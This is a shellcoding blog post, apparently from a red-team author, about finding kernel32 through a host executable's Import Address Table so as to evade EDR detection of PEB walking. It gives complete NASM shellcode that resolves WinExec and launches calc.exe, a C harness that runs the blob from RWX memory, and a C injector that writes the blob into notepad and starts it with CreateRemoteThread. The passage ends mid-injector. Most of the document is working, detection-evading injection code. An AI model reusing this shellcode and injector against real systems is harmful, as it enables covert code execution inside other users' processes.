---
title: "No PEB, No Problem: Walking the IAT Straight to Kernel32!"
header:
  teaser: "/assets/images/rcx_official_blob_capture.png"
categories:
  - Shellcoding
tags:
  - IAT
  - PEB
  - shellcode
  - kernel32
  - WinExec
  - module stomping
  - process injection
  - Windows 11
  - '2026'
  - g3tsyst3m
---

Most shellcode tutorials these days, my own included, all start the same way: *"okay, so how do we find kernel32.dll in memory?"* And 90% of the time the answer is **PEB walking**: hop through `ProcessEnvironment` → `Ldr` → `InMemoryOrderModuleList`, dereference a pile of pointers, and pray the structure layout matches whatever Windows build you're on.

I've been on the other side of that equation long enough to say: **there's another, let's call it... more inventive way to accomplish this. 😼** The PE header of the process you're already running inside has a static, documented, version-proof map of every DLL it imports. Walk that instead. In this post, I aim to do just that!  Let's get to it.

## Why Not the PEB?

Look, PEB walking works. But it comes with baggage:

- **Structure drift.** The PEB and loader data structures are undocumented. Microsoft explicitly warns that the layout can change, so hardcoded offsets are a coin flip across Windows builds.
- **Pointer chasing.** You’re walking a chain of OS-maintained structures that live in userland. Any EDR that hooks or monitors those reads (or just signatures the classic gs:[0x60] → Ldr → InMemoryOrderModuleList pattern) sees a PEB walk from a mile away.
- **It's the default.** Blue teams know it, yara rules know it, and it's highly likely every x86/x64 shellcoding course you bought teaches it.

The Import Address Table, by contrast, is **static, documented, and always there**. Every EXE linked with the CRT imports kernel32.dll: the CRT itself pulls it in. And the IAT is just data inside the image you're already running in: no kernel structures, no pointer chains through loader internals, just arithmetic on PE headers.

The plan, in one picture:

<div style="max-width:580px;margin:26px auto;">
  <div style="border:1px dashed #00adb5;border-radius:999px;padding:10px 22px;text-align:center;background:rgba(0,173,181,0.06);">
    <strong style="color:#00adb5;letter-spacing:0.5px;">YOUR SHELLCODE</strong>
    <span style="color:#9aa4b2;font-size:0.85em;">(PIC, flat binary, no .data)</span>
  </div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="background:#1f242c;border:1px solid rgba(255,255,255,0.14);border-left:3px solid #00adb5;border-radius:8px;padding:14px 18px;box-shadow:0 2px 10px rgba(0,0,0,0.30);">
    <div style="color:#00adb5;font-weight:700;font-size:0.78em;letter-spacing:1.5px;margin-bottom:6px;">PHASE 1</div>
    <div style="color:#eaeaea;font-size:0.95em;line-height:1.55;">Walk the host EXE's import descriptors, find the <code>kernel32.dll</code> entry, grab its IAT thunk array</div>
  </div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="background:#1f242c;border:1px solid rgba(255,255,255,0.14);border-left:3px solid #00adb5;border-radius:8px;padding:14px 18px;box-shadow:0 2px 10px rgba(0,0,0,0.30);">
    <div style="color:#00adb5;font-weight:700;font-size:0.78em;letter-spacing:1.5px;margin-bottom:6px;">PHASE 2</div>
    <div style="color:#eaeaea;font-size:0.95em;line-height:1.55;">For each thunk, find the module it points into and <strong>VALIDATE</strong> it by export name <code>== "kernel32.dll"</code></div>
  </div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="background:#1f242c;border:1px solid rgba(255,255,255,0.14);border-left:3px solid #00adb5;border-radius:8px;padding:14px 18px;box-shadow:0 2px 10px rgba(0,0,0,0.30);">
    <div style="color:#00adb5;font-weight:700;font-size:0.78em;letter-spacing:1.5px;margin-bottom:6px;">PHASE 3</div>
    <div style="color:#eaeaea;font-size:0.95em;line-height:1.55;">Parse kernel32's export table, resolve <code>WinExec</code>, call it</div>
  </div>
  <div style="text-align:center;color:#7d8794;font-size:1.15em;line-height:1;margin:10px 0;">&#9660;</div>
  <div style="border:1px solid #3fb950;border-radius:999px;padding:10px 26px;text-align:center;background:rgba(63,185,80,0.08);">
    <strong style="color:#3fb950;">calc.exe</strong> <span style="font-size:1.05em;">&#127881;</span>
  </div>
</div>

The middle step is where the fun (and the traps) are.

## Ground Rules: PIC or Nothing

Everything here is a NASM **flat binary** (`nasm -f bin`). No `.data`, no `.bss`, no link-time imports, no relocations. That forces some discipline:

- **Get your own VA** with the classic `call $+5` / `pop reg` trick.
- **Build strings on the stack** from null-free dword immediates (x64 has no `mov [m64], imm64`; you'll meet this constraint again shortly).
- **Save/restore every callee-saved register**: this blob gets called from host threads.
- **Every failure path returns its own diagnostic code** (0x11, 0x12, 0x13...). Flat-bin-safe observability: when something fails, the thread exit code tells you exactly where.

Prologue and stack scratch, straight from the source:

```nasm
BITS 64
section .text
global _start
_start:
    push rsi
    push rbx
    push rbp
    push r12
    push r13
    push r14
    call $+5
.pop_here:
    pop  rsi                         ; rsi = own VA (PIC)
    sub  rsp, 40                     ; 40B frame: 6 pushes + 40 keeps rsp 16-aligned for the WinExec call
    ; ---- stack scratch layout ----
    ; [rsp+0]  = "calc.exe" + NUL (two dwords + zero dword; x64 has no m64,imm64)
    ; [rsp+16] = "kernel32.dll" name buffer     (locator compare target)
    mov  dword [rsp+0], 0x636C6163   ; "calc"
    mov  dword [rsp+4], 0x6578652E   ; ".exe"
    mov  dword [rsp+8], 0            ; NUL-terminate
    mov  dword [rsp+16], 0x6E72656B     ; "kern"
    mov  dword [rsp+20], 0x32336C65     ; "el32"
    mov  dword [rsp+24], 0x6C6C642E     ; ".dll"
    lea  rbp, [rsp+16]                 ; rbp = kernel32.dll name buffer
    mov  r11, 0x2020202020202020       ; case-fold mask
```

Note the `mov r11, 0x20202020...`: that's our **case-folding mask**, and it's going to do a lot of heavy lifting. OR any ASCII letter with `0x20` and uppercase becomes lowercase; digits and dots are untouched. One qword OR per compare, no toupper loop anywhere. 🔡

## The Dilemma

Here is the chicken-and-egg problem, stated before a single instruction gets written: **in order to walk the IAT, we first need to know the base address of the parent process.** The IAT is not where shellcode happens to land: it lives inside the host EXE's image, at a fixed offset (DataDirectory[1]) from that image's base. But our blob is PIC: flat binary, no relocations, no link-time knowledge of anything. So before Phase 1 can start, the blob has to answer the question: *where is the image I am supposed to walk?*

Here's how we worked that out. Two paths, depending on where the blob is running:

- **Running in-EXE (the test harness):** the blob is already inside the host image, so it scans backward from its own VA, page by page, hunting for `MZ` plus a valid PE signature. The base is right there; it just has to be found. That is the self-scan path in the Phase 1 listing.
- **Running injected into another process:** now the blob lives in notepad's memory, and notepad's base is known on the injector side, not inside the blob. So we hand it over, and x64 makes the handoff nearly free: `CreateRemoteThread`'s `lpParameter` becomes the first argument of the thread's start routine, and the first argument lands in **rcx**. That gives the blob an entry convention: **rcx = host EXE base; rcx == 0 means self-scan.** One `test rcx, rcx` / `jnz` at the top splits the two paths.

That convention is the thread this post pulls on. Phase 1 implements the branch, and the Stage 2 section proves the rcx channel end-to-end, including the x64dbg capture of RCX holding notepad's base at blob entry. 🐣

## Phase 1: The IAT Walk

First, find the host EXE's base. This is the Dilemma from above, resolved: when running in-EXE (test harness), the blob finds itself by scanning backward from its own VA for an MZ+PE header. When injected into another process, we pass the host base in **rcx** via `CreateRemoteThread`'s lpParameter (full proof in the injection section):

```nasm
    ; ================= PHASE 1: locate host EXE base =================
    ; Injection path: rcx = host EXE base (CreateRemoteThread lpParameter).
    ; Self-scan path: rcx == 0 -> scan backward from own VA for MZ+PE.
    test rcx, rcx
    jnz  .use_passed_base
    and  rsi, -4096
    xor  r8d, r8d
.exe_page:
    cmp  word [rsi], 05A4Dh          ; 'MZ'
    jne  .exe_next
    mov  edx, [rsi + 0x3C]           ; e_lfanew
    cmp  edx, 0x400                  ; sanity: 0 < e_lfanew < 1 KiB
    jae  .exe_next
    cmp  dword [rsi + rdx], 00004550h ; PE signature
    jne  .exe_next
    jmp  .have_exe
.exe_next:
    sub  rsi, 0x1000
    inc  r8d
    cmp  r8d, 0x4000                 ; 64 MiB cap
    jb   .exe_page
    mov  eax, 0x11                   ; DIAG: no EXE base
    jmp  .fail
.use_passed_base:
    mov  rsi, rcx                    ; rsi = injected host EXE base
.have_exe:
    mov  rbx, rsi                    ; rbx = EXE base
```

From the base: NT headers (`[rbx+0x3C]` → e_lfanew), then **DataDirectory[1]** (the import directory, at NT+0x90 for PE32+) gives us the `IMAGE_IMPORT_DESCRIPTOR` array. Each descriptor is 20 bytes; an all-zero descriptor is the terminator. We OR-fold the name field and look for `kernel32.dll`:

```nasm
    add  rax, 0x90                   ; Import dir, PE32+
    ...
.desc:
    mov  r13d, [r12 + 0x0C]          ; Name RVA
    test r13d, r13d
    jz   .f_noterm                   ; terminator -> no kernel32
    mov  rax, [rbx + r13]            ; first 8 bytes of host name
    or   rax, r11
    cmp  rax, [rbp]                  ; == "kernel32" (folded)
    jne  .desc_skip
    mov  eax, [rbx + r13 + 8]        ; bytes 8..11 = ".dll"
    or   eax, 0x20202020
    cmp  eax, [rbp+8]
    jne  .desc_skip
    ; match -> grab IAT
    mov  eax, [r12 + 0x10]           ; FirstThunk (IAT) RVA
    ...
    lea  r14, [rbx + rax]            ; IAT array of absolute VAs
```

## The Trap: The First Thunk Is NOT Necessarily kernel32 🪤

Here's where the naive version of this technique dies. The obvious move is: take the first bound thunk, page-walk backward to its MZ header, done. **Wrong.** Windows exports get *forwarded* between kernel32, kernelbase, and ntdll, and the loader binds thunks to whichever module actually implements the function.

I measured this on a real Win11 26H2 box, parsed kernel32's export directory and probed all 60 exports at runtime:

- **48/60** resolve to real kernel32 code
- **7** resolve into **ntdll** (HeapAlloc, DecodePointer, EncodePointer, InitializeSListHead, Enter/LeaveCriticalSection, AcquireSRWLockExclusive)
- **1** into **kernelbase** (InitOnceExecuteOnce)

And in the live host EXE, `iat[0]` and `iat[1]` pointed into **ntdll** while `iat[2]` was the first kernel32 thunk. Trust `iat[0]` and you hand back ntdll's base. Trust an MZ walk from any thunk and you get the module that *owns* that thunk, which forwarding makes a moving target.

So: walk **every** thunk, and validate each candidate two ways:

1. **Containment**: the thunk VA must lie inside `[base, base + SizeOfImage)`.
2. **Export identity**: the candidate's `IMAGE_EXPORT_DIRECTORY.Name` must be exactly `kernel32.dll`.

That second check is the real discriminator. A bound thunk inside ntdll passes containment (it *is* inside ntdll's image); only the export name rejects it. And compare the **full 12 bytes**, because `kernel32.dll` and `KERNELBASE.dll` both start with `KERN...`; a first-4-byte check collides.

```nasm
.iat:
    mov  rax, [r14 + rcx*8]
    cmp  rax, 0x10000                ; reject 0 / non-user-mode VAs
    jb   .iat_next
    mov  rdx, rax                    ; rdx = candidate thunk VA
    mov  rbx, rax
    and  rbx, -4096
    xor  r13d, r13d
.mz_walk:
    cmp  word [rbx], 05A4Dh
    je   .candidate
    sub  rbx, 0x1000
    inc  r13d
    cmp  r13d, 0x1000                ; 16 MiB cap
    jb   .mz_walk
    jmp  .iat_next
.candidate:
    ; (a) thunk VA must lie in [base, base + SizeOfImage)
    mov  r10d, [rbx + 0x3C]          ; e_lfanew
    add  r10, rbx                    ; NT headers (reused below)
    mov  r8d, [r10 + 0x50]           ; SizeOfImage
    cmp  rdx, rbx
    jb   .iat_next
    add  r8, rbx
    cmp  rdx, r8
    jae  .iat_next
    ; (b) candidate's export-directory name must be "kernel32.dll" (OR-fold)
    mov  eax, [r10 + 0x88]           ; DataDirectory[0] (Export) RVA
    ...
    mov  r10, [rax]                  ; first 8 bytes
    or   r10, r11
    cmp  r10, [rbp]
    jne  .iat_next
    mov  r9d, [rax+8]                ; bytes 8..11 = ".dll"
    or   r9d, 0x20202020
    cmp  r9d, [rbp+8]
    jne  .iat_next
    ; matched: rbx = kernel32.dll base
    jmp  .phase2
```

This validated walk matched `GetModuleHandleA("kernel32")` exactly on every ASLR re-run of the test box. The unvalidated version returned ntdll. 🐱

## Phase 2: Resolve WinExec from the Export Table

kernel32's base in `rbx`, now dig into its `IMAGE_EXPORT_DIRECTORY` (DataDirectory[0], NT+0x88). Three parallel arrays: names, ordinals, functions. We OR-fold each export name and compare against `WinExec`:

```nasm
.phase2:
    mov  r10, rbx                    ; r10 = kernel32 base
    ...
    mov  ecx, [rax + 0x20]           ; AddressOfNames RVA
    add  rcx, r10                    ; rcx = RVA[] of export names
    mov  r12d, [rax + 0x24]          ; AddressOfNameOrdinals RVA
    add  r12, r10                    ; r12 = WORD[] of ordinals
    mov  r14d, [rax + 0x1C]          ; AddressOfFunctions RVA
    add  r14, r10                    ; r14 = DWORD[] of function RVAs
    mov  rdx, 0x20636578656E6977     ; movabs: folded "WinExec\0" (NUL|0x20 = 0x20; x64 cmp has no imm64 form)
    xor  esi, esi                    ; name index i
.exp_names:
    mov  eax, [rcx + rsi*4]          ; name[i] RVA
    add  rax, r10                    ; name VA
    mov  rax, [rax]                  ; first 8 bytes of export name (qword)
    or   rax, r11                    ; fold case
    cmp  rax, rdx                    ; == "WinExec\0" folded
    jne  .exp_next
    ; match: ordinal = ordinals[i] (WORD), funcRVA = functions[ordinal] (DWORD)
    movzx eax, word [r12 + rsi*2]    ; ordinal
    mov  eax, [r14 + rax*4]          ; function RVA (WinExec is real kernel32 code)
    add  rax, r10                    ; rax = WinExec VA
```

Two sneaky details worth calling out:

- **The folded constant includes the NUL.** We OR-fold a qword read of a NUL-terminated name, and `0x00 | 0x20 = 0x20`, so folded `"WinExec\0"` is `0x20636578656E6977`, not `0x0063...`. The 0x20 slot doubles as a free length check (a longer export name only matches if its 8th character is a space, which export names never contain).
- **x64 has no `cmp r64, imm64`.** That's why the constant is hoisted into `rdx` with `movabs` (well, `mov rdx, imm64` assembles to it) outside the loop.

## Phase 3: Call It

`WinExec("calc.exe", SW_SHOWNORMAL)`: the command line is already sitting on the stack from the prologue:

```nasm
    ; ---- PHASE 3: call WinExec("calc.exe", SW_SHOWNORMAL) ----
    lea  rcx, [rsp+0]                ; lpCmdLine -> stack "calc.exe"
    mov  edx, 1                      ; uCmdShow = SW_SHOWNORMAL
    call rax                         ; WinExec
    jmp  .ret                        ; WinExec returns when calc.exe exits
```

One gotcha that will bite you the moment your blob *calls* something instead of just returning: **stack alignment**. At entry, rsp ≡ 8 (mod 16). Six pushes keep that phase; `sub rsp, 40` brings rsp back to ≡ 0 (mod 16), aligned for the call. Get this wrong and the callee's SSE spills AV on the first run, and you'll spend an hour wondering why. 💀

## Locating kernel32 base + WinExec via IAT - Assembly Code In-Full

The whole blob: One flat binary, no PEB, no externs, no `.data`, no relocations. Every excerpt above is a section of this one file:

```nasm
; k32_winexec_calc.asm -- full chain: IAT-walk -> kernel32 base -> export lookup -> WinExec("calc.exe").
; Extends the k32base_slim locator: once the base is found, parse kernel32's
; IMAGE_EXPORT_DIRECTORY, OR-fold match "WinExec", resolve its RVA, and call it
; with a stack-built "calc.exe" string. No PEB, no externs, no .data, no relocs.
; Returns rax = WinExec's return (exit code) if it ever returns; diag codes on failure.
; Entry convention: rcx = host EXE base (0 = self-scan from own VA for MZ+PE).
;   CreateRemoteThread injection passes the target module base via lpParameter -> rcx;
;   the in-EXE harness passes 0 and lets the backward scan find its own image.
; Build: nasm -f bin -o k32_winexec_calc.bin k32_winexec_calc.asm
BITS 64
section .text
global _start
_start:
    push rsi
    push rbx
    push rbp
    push r12
    push r13
    push r14
    call $+5
.pop_here:
    pop  rsi                         ; rsi = own VA (PIC)
    sub  rsp, 40                     ; 40B frame: 6 pushes + 40 keeps rsp 16-aligned for the WinExec call
    ; ---- stack scratch layout ----
    ; [rsp+0]  = "calc.exe" + NUL (two dwords + zero dword; x64 has no m64,imm64)
    ; [rsp+16] = "kernel32.dll" name buffer     (locator compare target)
    mov  dword [rsp+0], 0x636C6163   ; "calc"
    mov  dword [rsp+4], 0x6578652E   ; ".exe"
    mov  dword [rsp+8], 0            ; NUL-terminate
    mov  dword [rsp+16], 0x6E72656B     ; "kern"
    mov  dword [rsp+20], 0x32336C65     ; "el32"
    mov  dword [rsp+24], 0x6C6C642E     ; ".dll"
    lea  rbp, [rsp+16]                 ; rbp = kernel32.dll name buffer
    mov  r11, 0x2020202020202020       ; case-fold mask
    ; ================= PHASE 1: locate host EXE base =================
    ; Injection path: rcx = host EXE base (CreateRemoteThread lpParameter).
    ; Self-scan path: rcx == 0 -> scan backward from own VA for MZ+PE.
    test rcx, rcx
    jnz  .use_passed_base
    and  rsi, -4096
    xor  r8d, r8d
.exe_page:
    cmp  word [rsi], 05A4Dh          ; 'MZ'
    jne  .exe_next
    mov  edx, [rsi + 0x3C]           ; e_lfanew
    cmp  edx, 0x400                  ; sanity: 0 < e_lfanew < 1 KiB
    jae  .exe_next
    cmp  dword [rsi + rdx], 00004550h ; PE signature
    jne  .exe_next
    jmp  .have_exe
.exe_next:
    sub  rsi, 0x1000
    inc  r8d
    cmp  r8d, 0x4000                 ; 64 MiB cap
    jb   .exe_page
    mov  eax, 0x11                   ; DIAG: no EXE base
    jmp  .fail
.use_passed_base:
    mov  rsi, rcx                    ; rsi = injected host EXE base
.have_exe:
    mov  rbx, rsi                    ; rbx = EXE base
    ; --- NT headers -> DataDirectory[1] (Import) ---
    mov  eax, [rbx + 0x3C]
    add  rax, rbx
    add  rax, 0x90                   ; Import dir, PE32+
    mov  r12d, [rax]
    test r12d, r12d
    jz   .f_noimport
    lea  r12, [rbx + r12]            ; IMAGE_IMPORT_DESCRIPTOR[]
    ; --- scan descriptors for "kernel32.dll" (OR-fold) ---
.desc:
    mov  r13d, [r12 + 0x0C]          ; Name RVA
    test r13d, r13d
    jz   .f_noterm                   ; terminator -> no kernel32
    mov  rax, [rbx + r13]            ; first 8 bytes of host name
    or   rax, r11
    cmp  rax, [rbp]                  ; == "kernel32" (folded)
    jne  .desc_skip
    mov  eax, [rbx + r13 + 8]        ; bytes 8..11 = ".dll"
    or   eax, 0x20202020
    cmp  eax, [rbp+8]
    jne  .desc_skip
    ; match -> grab IAT
    mov  eax, [r12 + 0x10]           ; FirstThunk (IAT) RVA
    test eax, eax
    jz   .f_noiat
    lea  r14, [rbx + rax]            ; IAT array of absolute VAs
    xor  ecx, ecx                    ; thunk index
    ; --- walk thunks; each candidate module must validate ---
.iat:
    mov  rax, [r14 + rcx*8]
    cmp  rax, 0x10000                ; reject 0 / non-user-mode VAs
    jb   .iat_next
    mov  rdx, rax                    ; rdx = candidate thunk VA
    mov  rbx, rax
    and  rbx, -4096
    xor  r13d, r13d
.mz_walk:
    cmp  word [rbx], 05A4Dh
    je   .candidate
    sub  rbx, 0x1000
    inc  r13d
    cmp  r13d, 0x1000                ; 16 MiB cap
    jb   .mz_walk
    jmp  .iat_next
.candidate:
    ; (a) thunk VA must lie in [base, base + SizeOfImage)
    mov  r10d, [rbx + 0x3C]          ; e_lfanew
    add  r10, rbx                    ; NT headers (reused below)
    mov  r8d, [r10 + 0x50]           ; SizeOfImage
    cmp  rdx, rbx
    jb   .iat_next
    add  r8, rbx
    cmp  rdx, r8
    jae  .iat_next
    ; (b) candidate's export-directory name must be "kernel32.dll" (OR-fold)
    mov  eax, [r10 + 0x88]           ; DataDirectory[0] (Export) RVA
    test eax, eax
    jz   .iat_next
    add  rax, rbx                    ; IMAGE_EXPORT_DIRECTORY
    mov  eax, [rax + 0x0C]           ; Name RVA
    test eax, eax
    jz   .iat_next
    add  rax, rbx                    ; export name VA
    mov  r10, [rax]                  ; first 8 bytes
    or   r10, r11
    cmp  r10, [rbp]
    jne  .iat_next
    mov  r9d, [rax+8]                ; bytes 8..11 = ".dll"
    or   r9d, 0x20202020
    cmp  r9d, [rbp+8]
    jne  .iat_next
    ; matched: rbx = kernel32.dll base
    jmp  .phase2
.iat_next:
    inc  ecx
    cmp  ecx, 0x4000                 ; 16K thunk cap
    jb   .iat
    mov  eax, 0x15                   ; DIAG: IAT exhausted
    jmp  .fail
.desc_skip:
    add  r12, 20                     ; sizeof(IMAGE_IMPORT_DESCRIPTOR)
    jmp  .desc
.f_noimport:
    mov  eax, 0x12                   ; DIAG: no import directory
    jmp  .fail
.f_noterm:
    mov  eax, 0x13                   ; DIAG: terminator, no kernel32
    jmp  .fail
.f_noiat:
    mov  eax, 0x14                   ; DIAG: kernel32 desc has no IAT
    jmp  .fail
    ; ================= PHASE 2: resolve WinExec from kernel32's export table =================
.phase2:
    mov  r10, rbx                    ; r10 = kernel32 base
    mov  eax, [r10 + 0x3C]           ; e_lfanew
    add  rax, r10                    ; NT headers
    mov  eax, [rax + 0x88]           ; DataDirectory[0] (Export) RVA
    test eax, eax
    jz   .f_noexpdir
    add  rax, r10                    ; IMAGE_EXPORT_DIRECTORY
    mov  r13d, [rax + 0x18]          ; NumberOfNames
    test r13d, r13d
    jz   .f_nonames
    mov  ecx, [rax + 0x20]           ; AddressOfNames RVA
    add  rcx, r10                    ; rcx = RVA[] of export names
    mov  r12d, [rax + 0x24]          ; AddressOfNameOrdinals RVA
    add  r12, r10                    ; r12 = WORD[] of ordinals
    mov  r14d, [rax + 0x1C]          ; AddressOfFunctions RVA
    add  r14, r10                    ; r14 = DWORD[] of function RVAs
    mov  rdx, 0x20636578656E6977     ; movabs: folded "WinExec\0" (NUL|0x20 = 0x20; x64 cmp has no imm64 form)
    xor  esi, esi                    ; name index i
.exp_names:
    mov  eax, [rcx + rsi*4]          ; name[i] RVA
    add  rax, r10                    ; name VA
    mov  rax, [rax]                  ; first 8 bytes of export name (qword)
    or   rax, r11                    ; fold case
    cmp  rax, rdx                    ; == "WinExec\0" folded
    jne  .exp_next
    ; match: ordinal = ordinals[i] (WORD), funcRVA = functions[ordinal] (DWORD)
    movzx eax, word [r12 + rsi*2]    ; ordinal
    mov  eax, [r14 + rax*4]          ; function RVA (WinExec is real kernel32 code)
    add  rax, r10                    ; rax = WinExec VA
    ; ---- PHASE 3: call WinExec("calc.exe", SW_SHOWNORMAL) ----
    lea  rcx, [rsp+0]                ; lpCmdLine -> stack "calc.exe"
    mov  edx, 1                      ; uCmdShow = SW_SHOWNORMAL
    call rax                         ; WinExec
    jmp  .ret                        ; WinExec returns when calc.exe exits
.exp_next:
    inc  esi
    cmp  esi, r13d                   ; i < NumberOfNames
    jb   .exp_names
    mov  eax, 0x16                   ; DIAG: WinExec not found
    jmp  .fail
.f_noexpdir:
    mov  eax, 0x17                   ; DIAG: kernel32 has no export directory
    jmp  .fail
.f_nonames:
    mov  eax, 0x18                   ; DIAG: export table has no names
    jmp  .fail
    ; ================= exit paths =================
.fail:
    xor  edx, edx
.ret:
    add  rsp, 40
    pop  r14
    pop  r13
    pop  r12
    pop  rbp
    pop  rbx
    pop  rsi
    ret
```

## Generating the PIC-Friendly Shellcode

`nasm -f bin` strips the source down to a flat binary: no PE headers, no sections, no relocations.  However!  The C harnesses can't `#include` a .bin, so the next step converts it into a C array. 

Let's Assemble it:

```
nasm -f bin -o k32_winexec_calc.bin k32_winexec_calc.asm
```

The conversion is a few lines of Python that read the .bin and print each byte into an initializer. This is the embed step from the repo's `build.sh` (step 2 of 4, written for the earlier locator):

```bash
python3 - "$SZ" <<'PY' > shellcode_blob.h
import sys
sz = int(sys.argv[1])
data = open('k32base_pic.bin','rb').read()
assert len(data) == sz, (len(data), sz)
print('/* auto-generated from k32base_pic.bin -- do not edit */')
print('static const unsigned char k32sc[] = {')
for i in range(0, len(data), 12):
    print('    ' + ','.join(str(b) for b in data[i:i+12]) + ',')
print('};')
print(f'static const unsigned int k32sc_len = {len(data)};')
PY
```

For the WinExec chain the dump makes two changes: it prints hex bytes instead of decimal, and it skips the array declaration so the harness wraps the include inside its own initializer:

```c
/* generated from k32_winexec_calc.bin -- keep in sync */
static const unsigned char sc[] = {
#include "winexec_blob.h"
};
static const unsigned int sc_len = sizeof(sc);
```

The generated header looks like this, bytes only, 12 per line:

```c
/* auto-generated from k32_winexec_calc.bin -- do not edit */
    0x56,0x53,0x55,0x41,0x54,0x41,0x55,0x41,0x56,0xe8,0x00,0x00,
    0x00,0x00,0x5e,0x48,0x83,0xec,0x28,0xc7,0x04,0x24,0x63,0x61,
    0x6c,0x63,0xc7,0x44,0x24,0x04,0x2e,0x65,0x78,0x65,0xc7,0x44,
```

The same .bin feeds the C++ module stomp injector in a second format: `winexec_blob.hex` is the identical set of bytes as a dash-separated string, which is exactly the `payloadHex` literal you'll see in `modstomp_iat.cpp`. 

Okay!  Let's be moving on.

## Test It In-EXE First

Before any injection, run the blob inside its own EXE with the CRT as the host fixture (the EXE's import table *is* the test fixture; it imports kernel32 as desc[0]). The harness `VirtualProtect's` its own `.rdata` copy to RWX and calls it. Full source, `test_winexec.c`:

```c
/* test_winexec.c -- harness for k32_winexec_calc.bin
 * Embeds the PIC blob, makes it RWX, calls it. The blob:
 *   1) locates kernel32 via the host EXE's IAT (same technique as k32base_slim)
 *   2) resolves WinExec from kernel32's export table
 *   3) calls WinExec("calc.exe", SW_SHOWNORMAL)
 * Prints the blob's return value. Calc's exit code comes back in rax when
 * WinExec returns (calc must be closed for the harness to finish).
 * Build (mingw cross): x86_64-w64-mingw32-gcc -o test_winexec.exe test_winexec.c -Wl,--subsystem,console
 */
#include <windows.h>
#include <stdio.h>

/* generated from k32_winexec_calc.bin -- keep in sync */
static const unsigned char sc[] = {
#include "winexec_blob.h"
};
static const unsigned int sc_len = sizeof(sc);

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);

    /* baseline: what GetModuleHandle says kernel32 is */
    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    printf("host kernel32 base (GetModuleHandleA): %p\n", (void*)k32);

    /* make the blob executable */
    DWORD oldprot;
    if (!VirtualProtect((LPVOID)sc, sc_len, PAGE_EXECUTE_READWRITE, &oldprot)) {
        printf("VirtualProtect failed (%lu)\n", GetLastError());
        return 1;
    }

    printf("calling blob (will WinExec calc.exe -- close calc to finish)...\n");
    /* arg 0 = self-scan path (blob lives inside this EXE). The injection
     * harness passes the host module base instead. */
    unsigned long long (*blob)(unsigned long long) = (unsigned long long (*)(unsigned long long))sc;
    unsigned long long ret = blob(0);
    printf("blob returned: 0x%llX\n", ret);

    /* restore protection */
    VirtualProtect((LPVOID)sc, sc_len, oldprot, &oldprot);
    return 0;
}
```

Note the explicit `blob(0)`. The untyped-call trap with rcx is the reason this line looks the way it does.  More on that in the injection section. 🔬

> The harness prints its `GetModuleHandleA` baseline, calls the blob, and `blob returned: 0x21` comes back. Calculator opens beside the console: the validated walk found the real kernel32 and WinExec fired.

<img src="/assets/images/test_winexec.png" alt="test_winexec.exe console output with the Calculator window beside it" width="1281" height="790" />

Run it three times so ASLR picks three different bases. If the validated walk matches kernel32 every time, you're ready for the next stage.

## Stage 2: Inject Into Notepad 💉

Classic delivery: find notepad's PID, `VirtualAllocEx` a fat RWX region, `WriteProcessMemory` the blob, `CreateRemoteThread`. But a **self-locating** blob breaks the moment you do this. The blob sits in notepad's *heap* now, not inside notepad's EXE image, so the backward MZ scan never reaches the base within its cap. It returns its "no EXE base" diag code (0x11) and exits. Silent no-op. I learned this the hard way: injector prints "Shellcode executed", no calculator, no error. 🤦

Here's the finished injector that solves it, `inject.c`, start to finish:

```c
#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>

// 1. Find notepad.exe PID
DWORD FindNotepadPID() {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { .dwSize = sizeof(pe) };
    DWORD pid = 0;
    if (snap != INVALID_HANDLE_VALUE) {
        if (Process32First(snap, &pe)) {
            do {
                if (!_stricmp(pe.szExeFile, "notepad.exe")) {
                    pid = pe.th32ProcessID;
                    break;
                }
            } while (Process32Next(snap, &pe));
        }
        CloseHandle(snap);
    }
    return pid;
}

// 2. Find the base address of the target's main module (the notepad.exe image)
HMODULE FindModuleBase(DWORD pid) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap == INVALID_HANDLE_VALUE) return NULL;
    MODULEENTRY32 me = { .dwSize = sizeof(me) };
    HMODULE base = NULL;
    if (Module32First(snap, &me)) {
        base = (HMODULE)me.modBaseAddr; // first module in the list = the EXE itself
    }
    CloseHandle(snap);
    return base;
}

static const char *diag_name(DWORD code) {
    switch (code) {
        case 0x11: return "no EXE base found (scan failed)";
        case 0x12: return "host has no import directory";
        case 0x13: return "no kernel32.dll in host imports";
        case 0x14: return "kernel32 import descriptor has no IAT";
        case 0x15: return "IAT exhausted, kernel32 not validated";
        case 0x16: return "WinExec not found in kernel32 exports";
        case 0x17: return "kernel32 has no export directory";
        case 0x18: return "kernel32 export table has no names";
        default:   return "unknown";
    }
}

int main() {
    // Load your shellcode from winexec_blob.h
    unsigned char shellcode[] = {
        #include "winexec_blob.h"
    };
    size_t sc_len = sizeof(shellcode);

    DWORD pid = FindNotepadPID();
    if (!pid) { printf("notepad not running\n"); return 1; }

    HMODULE base = FindModuleBase(pid);
    if (!base) { printf("could not read module base for PID %lu (err %lu)\n", pid, GetLastError()); return 1; }
    printf("notepad PID %lu, module base %p\n", pid, (void*)base);

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) { printf("OpenProcess failed: %lu\n", GetLastError()); return 1; }

    // 2. Allocate memory in notepad
    LPVOID remote = VirtualAllocEx(hProc, NULL, sc_len,
                                   MEM_COMMIT | MEM_RESERVE,
                                   PAGE_EXECUTE_READWRITE);
    if (!remote) { printf("VirtualAllocEx failed: %lu\n", GetLastError()); return 1; }

    // 3. Write shellcode
    SIZE_T written;
    if (!WriteProcessMemory(hProc, remote, shellcode, sc_len, &written)) {
        printf("WriteProcessMemory failed: %lu\n", GetLastError()); return 1;
    }

    // 4. Execute -- lpParameter lands in rcx, which the blob now uses as the
    //    host EXE base (injection path). WinExec blocks until calc.exe exits,
    //    so don't wait forever.
    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0,
                                         (LPTHREAD_START_ROUTINE)remote,
                                         (LPVOID)base,   // <-- host base via rcx
                                         0, NULL);
